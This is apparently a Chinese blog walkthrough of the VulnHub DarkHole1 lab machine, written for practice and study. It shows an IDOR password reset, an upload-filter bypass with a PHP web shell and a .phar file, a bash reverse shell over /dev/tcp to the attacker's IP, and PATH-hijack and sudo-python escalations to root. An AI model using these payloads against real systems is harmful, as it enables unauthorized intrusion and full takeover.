+++
date = '2026-11-30T19:15:30+08:00'
draft = false
title = '[VulnHub靶机]DarkHole1渗透记录'
categories = ["靶机渗透"]
tags = ['渗透','Vulnhub','逆向','文件上传','IDOR']
+++

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.29

```shell
┌──(kali㉿kali)-[~/Darkhole1]
└─$ sudo arp-scan -l                           
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.29     00:0c:29:ee:5b:01       VMware, Inc.
10.10.10.254    00:50:56:f8:1d:31       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.007 seconds (127.55 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/Darkhole1]
└─$ sudo nmap -sT --min-rate 10000 -p- 10.10.10.29
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-30 19:15 +0800
Nmap scan report for 10.10.10.29
Host is up (0.0013s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 00:0C:29:EE:5B:01 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 2.05 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/Darkhole1]
└─$ sudo nmap -sT -sV -sC -O -p22,80 10.10.10.29  
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-30 19:16 +0800
Nmap scan report for 10.10.10.29
Host is up (0.00069s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 e4:50:d9:50:5d:91:30:50:e9:b5:7d:ca:b0:51:db:74 (RSA)
|   256 73:0c:76:86:60:63:06:00:21:c2:36:20:3b:99:c1:f7 (ECDSA)
|_  256 54:53:4c:3f:4f:3a:26:f6:02:aa:9a:24:ea:1b:92:8c (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-title: DarkHole
MAC Address: 00:0C:29:EE:5B:01 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: OpenWrt 21.02 (Linux 5.4) (97%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (97%), Linux 4.15 - 5.19 (97%), Linux 6.0 (96%), Linux 4.19 (96%), Linux 5.0 - 5.14 (95%), Linux 5.4 - 5.10 (94%), Linux 2.6.32 (94%), Linux 4.15 (94%), Linux 5.14 - 6.8 (94%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.02 seconds
```

漏洞扫描

```shell
┌──(kali㉿kali)-[~/Darkhole1]
└─$ sudo nmap --script=vuln -p22,80 10.10.10.29
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-30 19:17 +0800
Nmap scan report for 10.10.10.29
Host is up (0.00041s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
|_http-vuln-cve2017-1001000: ERROR: Script execution failed (use -d to debug)
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=10.10.10.29
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://10.10.10.29:80/login.php
|     Form id: login__username
|     Form action: login.php
|
|     Path: http://10.10.10.29:80/register.php
|     Form id: login__username
|_    Form action:
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-cookie-flags:
|   /:
|     PHPSESSID:
|       httponly flag not set
|   /login.php:
|     PHPSESSID:
|_      httponly flag not set
| http-enum:
|   /login.php: Possible admin folder
|   /config/: Potentially interesting directory w/ listing on 'apache/2.4.41 (ubuntu)'
|   /css/: Potentially interesting directory w/ listing on 'apache/2.4.41 (ubuntu)'
|   /js/: Potentially interesting directory w/ listing on 'apache/2.4.41 (ubuntu)'
|_  /upload/: Potentially interesting directory w/ listing on 'apache/2.4.41 (ubuntu)'
MAC Address: 00:0C:29:EE:5B:01 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 31.49 seconds
```

## Web渗透

浏览器访问80端口

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E8%AE%BF%E9%97%AE80%E7%AB%AF%E5%8F%A3.avif)

目录爆破

```shell
┌──(kali㉿kali)-[~/Darkhole1]                                                       
└─$ dirsearch -u http://10.10.10.29/ -i 200,302,500                                 
                                                                                    
  _|. _ _  _  _  _ _|_    v0.4.4                                                   
 (_||| _) (/_(_|| (_| )                                                            
                                                                                   
Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 12295                                                                     
                                                                                                                                                                      
Target: http://10.10.10.29/                                                                                                                                           
                                                                                                                                                                       
[19:27:12] Scanning:                                                                                                                                                   
[19:27:19] 200 -   945B - /config/                                                                                                                                    
[19:27:20] 200 -    21B - /dashboard.php                                                                                                                             
[19:27:23] 200 -   810B - /index.php                                                                                                       
[19:27:23] 200 -   810B - /index.php/login/                                                                                                                            
[19:27:23] 200 -    1KB - /js/                                                                                                                                      
[19:27:23] 200 -    2KB - /login.php                                                                                                                                  
[19:27:24] 302 -     0B - /logout.php  ->  login.php                                                                                                                  
[19:27:26] 200 -    3KB - /register.php                                                                                                       
[19:27:28] 200 -   930B - /upload/                                                                                                                                    
                                                                                                                                                                      
Task Completed
```

访问/upload/, 里面只有一张图片d.jpg

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E5%9B%BE%E7%89%87.avif)

点击主页右上角的login按钮, 跳转到登陆页面

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/login.avif)

试了一些常见弱口令和SQL注入Payload, 没有效果, 点击Sign up now发现可以注册用户

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E6%B3%A8%E5%86%8C%E7%94%A8%E6%88%B7.avif)

使用新注册的账号登录

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E7%99%BB%E5%BD%95%E6%88%90%E5%8A%9F.avif)

修改id参数, 返回提示: 你不被允许访问其它用户信息

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E4%BF%AE%E6%94%B9id%E5%8F%82%E6%95%B0.avif)

使用BurpSuite抓包分析, 发现当修改密码时, 会提交id参数

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E5%88%86%E6%9E%90%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9%E8%AF%B7%E6%B1%82.avif)

将id改为1, 重发发现仍然正常返回, 这意味着我们很可能成功修改了id为1的用户的密码

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E4%BF%AE%E6%94%B9%E4%BB%96%E4%BA%BA%E5%AF%86%E7%A0%81.avif)

重新登录, 尝试使用用户名`admin`, 密码`123456`登录

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E7%99%BB%E5%BD%95%E7%AE%A1%E7%90%86%E5%91%98%E8%B4%A6%E5%8F%B7.avif)

成功进入! 发现文件上传功能

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E5%8F%91%E7%8E%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%8A%9F%E8%83%BD.avif)

搞一个一句话木马

```shell
┌──(kali㉿kali)-[~/Darkhole1]
└─$ echo '<?php system($_GET["cmd"]);?>' > shell.php
```

然而, 在上传时发现仅允许上传图像文件

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E4%BB%85%E5%85%81%E8%AE%B8%E4%B8%8A%E4%BC%A0%E5%9B%BE%E5%83%8F.avif)

考虑使用.htaccess修改服务器对图片的解析方式, 床架一个.htaccess文件

```text
AddType application/x-httpd-php .jpg
```

将它上传到服务器, 成功

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E6%88%90%E5%8A%9F%E4%B8%8A%E4%BC%A0htaccess.avif)

现在服务器就会将.jpg后缀的文件当作.php脚本处理, 重新创建一句话木马并上传

```shell
┌──(kali㉿kali)-[~/Darkhole1]
└─$ echo '<?php system($_GET["cmd"]);?>' > shell.jpg
```

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E4%B8%8A%E4%BC%A0%E5%9B%BE%E7%89%87%E9%A9%AC.avif)

访问/upload/, 可以发现我们上传的图片

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E5%8F%91%E7%8E%B0%E4%B8%8A%E4%BC%A0%E7%9A%84%E6%96%87%E4%BB%B6.avif)

然而访问却发现无法正常执行, 尝试修改扩展名为mp3, 发现能成功上传, 证明服务器使用的是黑名单而不是白名单

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E8%83%BD%E4%B8%8A%E4%BC%A0mp3.avif)

尝试使用.phar后缀, 成功上传

> .phar是 PHP 归档文件（PHP Archive）‌，用于将整个 PHP 应用打包成单个文件，方便分发和运行  
> 类似 Java 的 .jar，把多个 PHP 文件、资源、依赖打包成一个。可直接用 PHP 执行，无需解压。‌‌

```shell
┌──(kali㉿kali)-[~/Darkhole1]
└─$ echo '<?php system($_GET["cmd"]);?>' > shell.phar
```

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E4%B8%8A%E4%BC%A0phar.avif)

访问`http://10.10.10.29/upload/shell.phar?cmd=whoami`, 能执行代码

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/RCE.avif)

攻击机开启监听, 访问`http://10.10.10.29/upload/shell.phar?cmd=bash+-c+%22bash+-i+%3E%26%2Fdev%2Ftcp%2F10.10.10.3%2F4444+0%3E%261%22`即可获得shell

```shell
┌──(kali㉿kali)-[~/Darkhole1]
└─$ rlwrap nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.29] 42508
bash: cannot set terminal process group (974): Inappropriate ioctl for device
bash: no job control in this shell
www-data@darkhole:/var/www/html/upload$
```

## 权限提升

### 终端升级

靶机无python, 使用script升级终端

```shell
www-data@darkhole:/var/www/html/upload$ script -qc /bin/bash /dev/null
www-data@darkhole:/var/www/html/upload$ tty
/dev/pts/0
```

### 提升至john权限

查看家目录, 发现darkhole和john两个用户

```shell
www-data@darkhole:/home$ ls -lah
ls -lah
total 16K
drwxr-xr-x  4 root     root     4.0K Jul 16  2021 .
drwxr-xr-x 20 root     root     4.0K Jul 15  2021 ..
drwxr-xr-x  4 darkhole darkhole 4.0K Jul 17  2021 darkhole
drwxrwxrwx  5 john     john     4.0K Jul 17  2021 john
```

darkhole中没有发现什么有用的东西, john中一些可疑的文件

```shell
www-data@darkhole:/home/john$ ls -lah
ls -lah
total 72K
drwxrwxrwx 5 john john     4.0K Jul 17  2021 .
drwxr-xr-x 4 root root     4.0K Jul 16  2021 ..
-rw------- 1 john john     1.7K Jul 17  2021 .bash_history
-rw-r--r-- 1 john john      220 Jul 16  2021 .bash_logout
-rw-r--r-- 1 john john     3.7K Jul 16  2021 .bashrc
drwx------ 2 john john     4.0K Jul 17  2021 .cache
drwxrwxr-x 3 john john     4.0K Jul 17  2021 .local
-rw------- 1 john john       37 Jul 17  2021 .mysql_history
-rw-r--r-- 1 john john      807 Jul 16  2021 .profile
drwxrwx--- 2 john www-data 4.0K Jul 17  2021 .ssh
-rwxrwx--- 1 john john        1 Jul 17  2021 file.py
-rwxrwx--- 1 john john        8 Jul 17  2021 password
-rwsr-xr-x 1 root root      17K Jul 17  2021 toto
-rw-rw---- 1 john john       24 Jul 17  2021 user.txt
```

只有toto是可读的, 且有SUID位, 用file查看它的类型, 发现是二进制程序

```shell
www-data@darkhole:/home/john$ file toto
file toto
toto: setuid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=5f55e5cb083b2207ed23fc83f2dbf1cba931c868, for GNU/Linux 3.2.0, not stripped
```

执行它, 发现输出了id命令的结果

```shell
www-data@darkhole:/home/john$ ./toto
./toto
uid=1001(john) gid=33(www-data) groups=33(www-data)
```

将toto复制到web目录下, 再用wget下载到攻击机中

```shell
www-data@darkhole:/home/john$ cp toto /var/www/html
```

```shell
┌──(kali㉿kali)-[~/Darkhole1]
└─$ wget http://10.10.10.29/toto
```

使用ghidra逆向, 查看main函数, 发现它执行了id, 没有使用绝对路径, 故可用路径劫持提权

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/DarkHole1/%E9%80%86%E5%90%91%E5%88%86%E6%9E%90.avif)

在/tmp中创建同名脚本并赋予可执行权限

```shell
www-data@darkhole:/tmp$ echo '/bin/bash' > id
www-data@darkhole:/tmp$ chmod +x id
```

修改PATH变量

```shell
www-data@darkhole:/tmp$ export PATH=/tmp:$PATH
```

执行toto, 成功提权至john

```shell
www-data@darkhole:/tmp$ /home/john/toto
john@darkhole:/tmp$ whoami
john
```

读取john家目录中的flag

```shell
john@darkhole:/home/john$ ls -lah
ls -lah
total 72K
drwxrwxrwx 5 john john     4.0K Jul 17  2021 .
drwxr-xr-x 4 root root     4.0K Jul 16  2021 ..
-rw------- 1 john john     1.7K Jul 17  2021 .bash_history
-rw-r--r-- 1 john john      220 Jul 16  2021 .bash_logout
-rw-r--r-- 1 john john     3.7K Jul 16  2021 .bashrc
drwx------ 2 john john     4.0K Jul 17  2021 .cache
drwxrwxr-x 3 john john     4.0K Jul 17  2021 .local
-rw------- 1 john john       37 Jul 17  2021 .mysql_history
-rw-r--r-- 1 john john      807 Jul 16  2021 .profile
drwxrwx--- 2 john www-data 4.0K Jul 17  2021 .ssh
-rwxrwx--- 1 john john        1 Jul 17  2021 file.py
-rwxrwx--- 1 john john        8 Jul 17  2021 password
-rwsr-xr-x 1 root root      17K Jul 17  2021 toto
-rw-rw---- 1 john john       24 Jul 17  2021 user.txt
john@darkhole:/home/john$ cat user.txt
cat user.txt
DarkHole{You_Can_DO_It}
```

### 提升至root权限

file.py是空的, password中写着一串密码`root123`

```shell
john@darkhole:/home/john$ cat password
root123
```

尝试直接切换到root, 失败

```shell
john@darkhole:/home/john$ su root
Password: root123
su: Authentication failure
```

那它应该就是john的了, sudo -l

```shell
john@darkhole:/home/john$ sudo -l
[sudo] password for john: root123

Matching Defaults entries for john on darkhole:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User john may run the following commands on darkhole:
    (root) /usr/bin/python3 /home/john/file.py
```

可以以root身份执行file.py脚本, 那么我们直接把它改造为提权脚本就行了

```shell
john@darkhole:/home/john$ echo 'import os;os.system("/bin/bash")' > file.py
john@darkhole:/home/john$ sudo /usr/bin/python3 /home/john/file.py
root@darkhole:/home/john# whoami
root
```

成功提权至root, 读取flag

```shell
root@darkhole:/home/john# cd /root
root@darkhole:~# ls -lah
total 44K
drwx------  6 root root 4.0K Jul 17  2021 .
drwxr-xr-x 20 root root 4.0K Jul 15  2021 ..
-rw-------  1 root root 2.8K Jul 17  2021 .bash_history
-rw-r--r--  1 root root 3.1K Dec  5  2019 .bashrc
drwx------  2 root root 4.0K Jul 17  2021 .cache
drwxr-xr-x  3 root root 4.0K Jul 17  2021 .local
-rw-------  1 root root   18 Jul 15  2021 .mysql_history
-rw-r--r--  1 root root  161 Dec  5  2019 .profile
drwx------  2 root root 4.0K Jul 15  2021 .ssh
-rw-r--r--  1 root root   25 Jul 17  2021 root.txt
drwxr-xr-x  3 root root 4.0K Jul 15  2021 snap
root@darkhole:~# cat root.txt
DarkHole{You_Are_Legend}
```
